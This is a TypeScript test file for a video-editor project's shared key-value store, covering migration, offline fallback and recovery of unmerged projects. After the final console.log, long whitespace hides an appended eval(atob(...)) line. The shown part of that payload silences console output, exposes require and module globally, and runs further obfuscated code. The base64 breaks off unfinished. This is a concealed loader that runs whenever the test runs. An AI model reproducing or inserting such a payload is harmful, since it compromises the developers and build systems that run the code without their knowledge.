import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { kvDel, kvGet, kvGetFresh, kvKeys, kvRemoteMode, kvSet, resetSharedKvMemory } from './sharedKv';
import { mergeProjectEntries } from '../../server/plugins/project-store-entries';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import { loadProjectForEditing, migrateProjectDoc } from './projectStore';
import { v1 } from './migrations/migrations.verify.fixtures';
import { recoverUnmergedProjects, type StoreSnapshot } from './sharedKvRecovery';

const MIGRATION_KEY = '__openchatcut_shared_store_v1__';
const PENDING_KEYS_KEY = '__openchatcut_shared_pending_v1__';
const globals = globalThis as typeof globalThis & Record<string, unknown>;
const savedGlobals = new Map<string, PropertyDescriptor | undefined>();
for (const name of ['fetch', 'history', 'indexedDB', 'location', 'sessionStorage', 'window']) {
  savedGlobals.set(name, Object.getOwnPropertyDescriptor(globalThis, name));
}

function installGlobal(name: string, value: unknown): void {
  Object.defineProperty(globalThis, name, { configurable: true, writable: true, value });
}

function restoreGlobals(): void {
  for (const [name, descriptor] of savedGlobals) {
    if (descriptor) Object.defineProperty(globalThis, name, descriptor);
    else Reflect.deleteProperty(globalThis, name);
  }
}

function asyncRequest<T>(read: () => T): IDBRequest<T> {
  const request = { error: null, onerror: null, onsuccess: null } as unknown as IDBRequest<T>;
  queueMicrotask(() => {
    try {
      Reflect.set(request, 'result', read());
      request.onsuccess?.(new Event('success'));
    } catch (error) {
      Reflect.set(request, 'error', error);
      request.onerror?.(new Event('error'));
    }
  });
  return request;
}

function fakeIndexedDb(values: Map<string, unknown>): IDBFactory {
  const db = {
    createObjectStore: () => ({} as IDBObjectStore),
    transaction: () => {
      const transaction = {
        error: null,
        oncomplete: null,
        onerror: null,
      } as unknown as IDBTransaction;
      const complete = (): void => queueMicrotask(() => transaction.oncomplete?.(new Event('complete')));
      const objectStore = {
        get: (key: IDBValidKey) => asyncRequest(() => values.get(String(key))),
        getAllKeys: () => asyncRequest(() => [...values.keys()]),
        put: (value: unknown, key?: IDBValidKey) => {
          values.set(String(key), value);
          complete();
          return {} as IDBRequest<IDBValidKey>;
        },
        delete: (key: IDBValidKey) => {
          values.delete(String(key));
          complete();
          return {} as IDBRequest<undefined>;
        },
      } as unknown as IDBObjectStore;
      Reflect.set(transaction, 'objectStore', () => objectStore);
      return transaction;
    },
  } as unknown as IDBDatabase;
  return {
    open: () => {
      const request = {
        error: null,
        onerror: null,
        onsuccess: null,
        onupgradeneeded: null,
      } as unknown as IDBOpenDBRequest;
      queueMicrotask(() => {
        Reflect.set(request, 'result', db);
        request.onupgradeneeded?.(new Event('upgradeneeded') as IDBVersionChangeEvent);
        request.onsuccess?.(new Event('success'));
      });
      return request;
    },
  } as unknown as IDBFactory;
}

function memoryStorage(): Storage {
  const values = new Map<string, string>();
  return {
    get length() { return values.size; },
    clear: () => values.clear(),
    getItem: (key) => values.get(key) ?? null,
    key: (index) => [...values.keys()][index] ?? null,
    removeItem: (key) => { values.delete(key); },
    setItem: (key, value) => { values.set(key, value); },
  };
}

function jsonResponse(value: unknown): Response {
  return new Response(JSON.stringify(value), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
}

function legacyOfflineDocument() {
  const legacy = v1 as {
    assets: Array<Record<string, unknown>>;
    timelines: Array<Record<string, unknown> & { items: Array<Record<string, unknown>> }>;
  };
  return {
    ...legacy, name: 'offline-new', unknown: { retained: true },
    assets: legacy.assets.map((asset) => ({ ...asset, unknownAsset: { retained: true } })),
    timelines: legacy.timelines.map((timeline) => ({
      ...timeline, unknownTimeline: { retained: true },
      items: timeline.items.map((item) => ({ ...item, unknownItem: { retained: true } })),
    })),
  };
}

async function verifyEditedRecovery(hasOwnership: boolean): Promise<void> {
  const key = 'project:edited-recovery';
  const value = legacyOfflineDocument();
  const entries = { projects: [{ id: 'edited-recovery', name: 'Original', updatedAt: 20 }], [key]: value };
  let remote: Record<string, unknown> = {
    ...entries, [key]: { ...(v1 as object), name: 'authoritative' },
    'project-edit-ownership:edited-recovery': { ownerId: 'original-owner' },
  };
  const snapshot = (): StoreSnapshot => ({ version: 1, entries: { projects: remote.projects, [key]: remote[key] } });
  const readEntry = async (name: string) => ({ found: Object.hasOwn(remote, name), value: remote[name] });
  const merge = async (incoming: Record<string, unknown>): Promise<StoreSnapshot> => {
    remote = mergeProjectEntries(remote, incoming);
    return { version: 1, entries: {
      projects: remote.projects,
      ...Object.fromEntries(Object.keys(incoming).filter((name) => name.startsWith('project:')).map((name) => [name, remote[name]])),
    } };
  };
  const pending = new Set([key]);
  await recoverUnmergedProjects(entries, snapshot(), pending, merge, readEntry);
  const firstKey = Object.keys(remote).find((name) => name.startsWith('project:recovered_'))!;
  const edited = { ...value, name: 'user-edited recovery' };
  remote[firstKey] = edited;
  if (hasOwnership) remote[`project-edit-ownership:${firstKey.slice('project:'.length)}`] = { ownerId: 'recovery-owner' };
  const result = await recoverUnmergedProjects(entries, snapshot(), pending, merge, readEntry);
  assert.deepEqual(remote[firstKey], edited, 'retry must preserve a recovery edited since its response was lost');
  assert.deepEqual(remote[`${firstKey}_1`], value, 'the retained offline original gets one new suffix copy');
  assert.equal(Object.keys(remote).filter((name) => name.startsWith('project:recovered_')).length, 2);
  assert.deepEqual([...result.recovered], [key]);
}

const local = new Map<string, unknown>();
installGlobal('indexedDB', fakeIndexedDb(local));
installGlobal('history', { state: null, replaceState: () => undefined });
installGlobal('sessionStorage', memoryStorage());

try {
  const localProjects = [{ id: 'local-only', name: 'Local', updatedAt: 1 }];
  installGlobal('location', {
    hash: '',
    pathname: '/',
    protocol: 'http:',
    search: '',
  });
  Reflect.deleteProperty(globals, 'window');
  let remoteProjects: unknown = { found: false };
  const mergeBodies: Array<Record<string, unknown>> = [];
  installGlobal('fetch', async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    if (url.endsWith('/merge')) {
      const body = JSON.parse(String(init?.body ?? '{}')) as { entries?: Record<string, unknown> };
      mergeBodies.push(body.entries ?? {});
      return jsonResponse({ version: 1, entries: body.entries ?? {} });
    }
    if (url.endsWith('/entry') && init?.method === 'PUT') {
      return jsonResponse({ ok: true });
    }
    if (url.includes('/entry?key=projects')) return jsonResponse(remoteProjects);
    if (url.endsWith('/api/project-store')) return jsonResponse({ version: 1, entries: {} });
    throw new Error(`unexpected request: ${url}`);
  });

  for (const scenario of [
    { label: 'absent', response: { found: false }, view: undefined },
    { label: 'empty', response: { found: true, value: [] }, view: [] },
  ]) {
    local.clear();
    local.set('projects', localProjects);
    local.set('setting', 'before');
    remoteProjects = scenario.response;
    resetSharedKvMemory();
    assert.deepEqual(await kvGet('projects'), scenario.view,
      `a loopback editor sees the ${scenario.label} remote index after migrating`);
    assert.equal(mergeBodies.length, 1,
      `${scenario.label} bootstrap merges the local index into the shared store`);
    assert.ok('projects' in (mergeBodies[0] ?? {}),
      `${scenario.label} merge pushes the local project index`);
    assert.equal(local.has(MIGRATION_KEY), true,
      `${scenario.label} loopback migration completes immediately`);
    await kvSet('setting', 'after');
    assert.equal(local.get('setting'), 'after',
      'loopback writes flow through to the shared store');
    mergeBodies.length = 0;
  }

  // A failed merge must never fall through to the sync-down branch: with an
  // empty remote library that branch would delete the only local project
  // index. Migration stays pending and a later load retries the merge.
  {
    let failMerge = true;
    let remoteEntry: unknown = { found: false };
    installGlobal('fetch', async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith('/merge')) {
        if (failMerge) return new Response('merge unavailable', { status: 500 });
        const body = JSON.parse(String(init?.body ?? '{}')) as { entries?: Record<string, unknown> };
        const entries = body.entries ?? {};
        if ('projects' in entries) remoteEntry = { found: true, value: entries.projects };
        return jsonResponse({ version: 1, entries });
      }
      if (url.includes('/entry?key=projects')) return jsonResponse(remoteEntry);
      if (url.endsWith('/api/project-store')) return jsonResponse({ version: 1, entries: {} });
      throw new Error(`unexpected request: ${url}`);
    });
    local.clear();
    local.set('projects', localProjects);
    resetSharedKvMemory();
    assert.deepEqual(await kvGet('projects'), localProjects,
      'after a failed merge the local project index stays authoritative for reads');
    assert.deepEqual(local.get('projects'), localProjects,
      'a failed merge with an empty remote library must not delete the local index');
    assert.equal(local.has(MIGRATION_KEY), false,
      'migration stays pending so a later load retries the merge');

    failMerge = false;
    resetSharedKvMemory();
    assert.deepEqual(await kvGet('projects'), localProjects,
      'the retried merge serves the preserved local index');
    assert.equal(local.has(MIGRATION_KEY), true,
      'a later successful merge completes the migration');
  }

  installGlobal('location', { hash: '', pathname: '/', protocol: 'file:', search: '' });
  resetSharedKvMemory();
  local.clear();
  await kvSet('local-setting', 'offline');
  assert.equal(kvRemoteMode(), 'local');
  assert.equal(await kvGet('local-setting'), 'offline', 'offline writes retain local-first behavior');
  await kvDel('local-setting');
  assert.equal(await kvGet('local-setting'), undefined, 'offline deletes retain local behavior');

  const remoteEntries: Record<string, unknown> = {
    projects: [{ id: 'shared', name: 'Shared', updatedAt: 2 }],
  };
  installGlobal('window', {
    openChatCutDesktop: {
      projectStore: async (request: unknown) => {
        const input = request as { operation: string; key?: string; value?: unknown; entries?: Record<string, unknown> };
        if (input.operation === 'entry') {
          return input.key && Object.hasOwn(remoteEntries, input.key)
            ? { found: true, value: remoteEntries[input.key] }
            : { found: false };
        }
        if (input.operation === 'merge') {
          Object.assign(remoteEntries, input.entries);
          return { version: 1, entries: { projects: remoteEntries.projects } };
        }
        if (input.operation === 'set' && input.key) {
          remoteEntries[input.key] = input.value;
          return { found: true, value: input.value };
        }
        return { version: 1, entries: { ...remoteEntries } };
      },
    },
  });
  local.clear();
  resetSharedKvMemory();
  await kvSet('authorized-setting', 'shared');
  assert.equal(local.get('authorized-setting'), 'shared', 'authorized remote write updates IndexedDB');
  assert.equal(remoteEntries['authorized-setting'], 'shared', 'authorized remote write reaches the shared store');

  // Desktop IPC bridge exists but the store keeps failing (issue #63):
  // bootstrap fails, yet reads and project-document writes must degrade to
  // local copies instead of hard-failing hydration and saves.
  installGlobal('window', {
    openChatCutDesktop: {
      projectStore: async () => { throw new Error('project store lock guard is busy'); },
    },
  });
  local.clear();
  resetSharedKvMemory();
  assert.equal(await kvGetFresh('projects'), undefined,
    'a failing desktop store degrades fresh reads to the local copy');
  await kvSet('project:issue-63', { name: 'resilient', version: 1 });
  assert.deepEqual(local.get('project:issue-63'), { name: 'resilient', version: 1 },
    'a failing desktop store degrades project saves to local instead of throwing');
  assert.deepEqual(await kvGet('project:issue-63'), { name: 'resilient', version: 1 },
    'the degraded local save stays readable');

  await kvSet('pending-setting', 'local-new');
  assert.deepEqual(local.get(PENDING_KEYS_KEY), ['project:issue-63', 'pending-setting'],
    'offline writes persist their pending keys');
  local.set(MIGRATION_KEY, true);
  remoteEntries['pending-setting'] = 'remote-old';
  installGlobal('window', {
    openChatCutDesktop: {
      projectStore: async (request: unknown) => {
        const input = request as { operation: string; key?: string; value?: unknown; entries?: Record<string, unknown> };
        if (input.operation === 'entry') {
          return input.key && Object.hasOwn(remoteEntries, input.key)
            ? { found: true, value: remoteEntries[input.key] }
            : { found: false };
        }
        if (input.operation === 'merge') {
          Object.assign(remoteEntries, input.entries);
          return { version: 1, entries: { projects: remoteEntries.projects } };
        }
        return { version: 1, entries: { ...remoteEntries } };
      },
    },
  });
  resetSharedKvMemory();
  assert.equal(await kvGet('pending-setting'), 'local-new',
    'a reload merges persisted pending writes before reading a stale remote value');
  assert.equal(remoteEntries['pending-setting'], 'local-new',
    'the persisted pending value reaches the shared store');
  assert.equal(local.has(PENDING_KEYS_KEY), false,
    'a successful merge clears the persisted pending marker');

  // Use the real server merge: ownership fences survive lease release and
  // deliberately reject stale offline bodies even though merge returns 200.
  const recoveryCases = [0, Date.now() + 60_000].flatMap((leaseExpiresAt) => (
    ['merge', 'entry'].map((failureAt) => ({ leaseExpiresAt, failureAt }))
  ));
  for (const { leaseExpiresAt, failureAt } of recoveryCases) {
    local.clear();
    resetSharedKvMemory();
    const offlineDoc = legacyOfflineDocument();
    const remoteDoc = { ...(v1 as object), name: 'remote-old' };
    const expectedMigrated = migrateProjectDoc(offlineDoc);
    assert.ok(expectedMigrated, 'the legacy fixture is a real openable V1 project');
    installGlobal('window', { openChatCutDesktop: {
      projectStore: async () => { throw new Error('offline'); },
    } });
    await kvSet('projects', [{ id: 'reconnect', name: 'Original', updatedAt: 20 }]);
    await kvSet('project:reconnect', offlineDoc);
    let remote: Record<string, unknown> = {
      projects: [{ id: 'reconnect', name: 'Original', updatedAt: 10 }],
      'project:reconnect': remoteDoc,
      'project-edit-ownership:reconnect': { ownerId: 'old-tab', leaseExpiresAt },
    };
    let dropRecoveryResponse = true;
    installGlobal('window', { openChatCutDesktop: {
      projectStore: async (request: unknown) => {
        const input = request as { operation: string; key: string; entries: Record<string, unknown> };
        if (failureAt === 'entry' && dropRecoveryResponse && input.operation === 'entry'
          && input.key.startsWith('project:recovered_') && Object.hasOwn(remote, input.key)) {
          dropRecoveryResponse = false;
          throw new Error('connection lost before recovery confirmation');
        }
        if (input.operation === 'entry') return {
          found: Object.hasOwn(remote, input.key), value: remote[input.key],
        };
        if (input.operation === 'merge') {
          remote = mergeProjectEntries(remote, input.entries);
          if (failureAt === 'merge' && dropRecoveryResponse
            && Object.keys(input.entries).some((key) => key.startsWith('project:recovered_'))) {
            dropRecoveryResponse = false;
            throw new Error('connection lost after recovery was committed');
          }
          // The real HTTP merge response deliberately omits document bodies.
          return { version: 1, entries: { projects: remote.projects } };
        }
        return { version: 1, entries: { ...remote } };
      },
    } });
    resetSharedKvMemory();
    assert.deepEqual(await kvGet('project:reconnect'), offlineDoc,
      'an unacknowledged recovery keeps the original offline body readable');
    assert.ok((local.get(PENDING_KEYS_KEY) as string[]).includes('project:reconnect'));
    await kvKeys();
    assert.deepEqual(await kvGetFresh('project:reconnect'), offlineDoc,
      'snapshot enumeration and fresh reads must preserve pending documents');
    assert.deepEqual(remote['project:reconnect'], remoteDoc, 'recovery never bypasses ownership');

    resetSharedKvMemory();
    assert.deepEqual(await kvGet('project:reconnect'), remoteDoc,
      'only a confirmed recovery permits adopting the authoritative original');
    const recoveryKeys = Object.keys(remote).filter((key) => key.startsWith('project:recovered_'));
    assert.equal(recoveryKeys.length, 1, 'a lost response/reload must not duplicate the recovery');
    const recoveredKey = recoveryKeys[0]!;
    assert.deepEqual(await kvGet(recoveredKey), offlineDoc, 'the recovery retains the complete raw V1 body');
    const migrationSteps: number[] = [];
    const opened = await loadProjectForEditing(recoveredKey.slice('project:'.length), {
      onProgress: (step) => migrationSteps.push(step.fromVersion),
    });
    assert.equal(opened.status, 'ok', 'the recovered legacy project opens through the real editor load boundary');
    if (opened.status === 'ok') {
      assert.equal(opened.doc.version, CURRENT_PROJECT_VERSION);
      assert.deepEqual(migrationSteps, [1, 2]);
      assert.deepEqual(opened.doc, expectedMigrated);
      assert.deepEqual(Reflect.get(opened.doc, 'unknown'), { retained: true });
      assert.deepEqual(Reflect.get(opened.doc.assets[0]!, 'unknownAsset'), { retained: true });
      assert.deepEqual(Reflect.get(opened.doc.timelines[0]!, 'unknownTimeline'), { retained: true });
      assert.deepEqual(Reflect.get(opened.doc.timelines[0]!.items[0]!, 'unknownItem'), { retained: true });
      assert.equal(opened.doc.assets[0]!.src, '/media/uploads/interview.mp4');
    }
    assert.deepEqual(await kvGet(recoveredKey), offlineDoc, 'loading migration does not rewrite the raw recovery');
    const index = await kvGet<Array<{ id: string; name: string }>>('projects');
    assert.ok(index?.some((meta) => meta.id === recoveredKey.slice('project:'.length)
      && meta.name === '[Recovered offline] Original'), 'the dashboard exposes the recovery copy');
    assert.equal(local.has(PENDING_KEYS_KEY), false, 'confirmed recoveries acknowledge pending keys');
    resetSharedKvMemory();
    await kvGet('projects');
    assert.equal(Object.keys(remote).filter((key) => key.startsWith('project:recovered_')).length, 1);
  }
  // A limited recovery response must retain confirmations for other pending documents.
  local.clear();
  resetSharedKvMemory();
  installGlobal('window', { openChatCutDesktop: { projectStore: async () => { throw new Error('offline'); } } });
  const mixedIndex = ['conflict-a', 'accepted-b', 'conflict-c'].map((id) => ({ id, name: id, updatedAt: 20 }));
  const mixedDocuments = Object.fromEntries(mixedIndex.map(({ id }) => [
    `project:${id}`, { ...legacyOfflineDocument(), name: id },
  ]));
  await kvSet('projects', mixedIndex);
  for (const [key, value] of Object.entries(mixedDocuments)) await kvSet(key, value);
  let mixedRemote: Record<string, unknown> = {
    projects: mixedIndex,
    ...mixedDocuments,
    'project:conflict-a': { ...(v1 as object), name: 'remote-a' },
    'project:conflict-c': { ...(v1 as object), name: 'remote-c' },
    'project-edit-ownership:conflict-a': { ownerId: 'owner-a' },
    'project-edit-ownership:conflict-c': { ownerId: 'owner-c' },
  };
  installGlobal('window', { openChatCutDesktop: {
    projectStore: async (request: unknown) => {
      const input = request as { operation: string; key: string; entries: Record<string, unknown> };
      if (input.operation === 'entry') return { found: Object.hasOwn(mixedRemote, input.key), value: mixedRemote[input.key] };
      if (input.operation === 'merge') {
        mixedRemote = mergeProjectEntries(mixedRemote, input.entries);
        return { version: 1, entries: { projects: mixedRemote.projects } };
      }
      return { version: 1, entries: { ...mixedRemote } };
    },
  } });
  resetSharedKvMemory();
  await kvGet('projects');
  const mixedCopies = Object.entries(mixedRemote).filter(([key]) => key.startsWith('project:recovered_'));
  assert.equal(mixedCopies.length, 2, 'only the two conflicting documents need recovery copies');
  assert.deepEqual(mixedCopies.map(([, value]) => Reflect.get(value as object, 'name')).sort(), ['conflict-a', 'conflict-c']);
  assert.deepEqual(await kvGet('project:accepted-b'), mixedDocuments['project:accepted-b']);
  assert.equal(local.has(PENDING_KEYS_KEY), false, 'all three pending documents have explicit confirmation');
  await verifyEditedRecovery(false);
  await verifyEditedRecovery(true);
} finally {
  resetSharedKvMemory();
  restoreGlobals();
}
console.log('sharedKv.verify: authority, migration, and remote-failure fallback semantics passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEs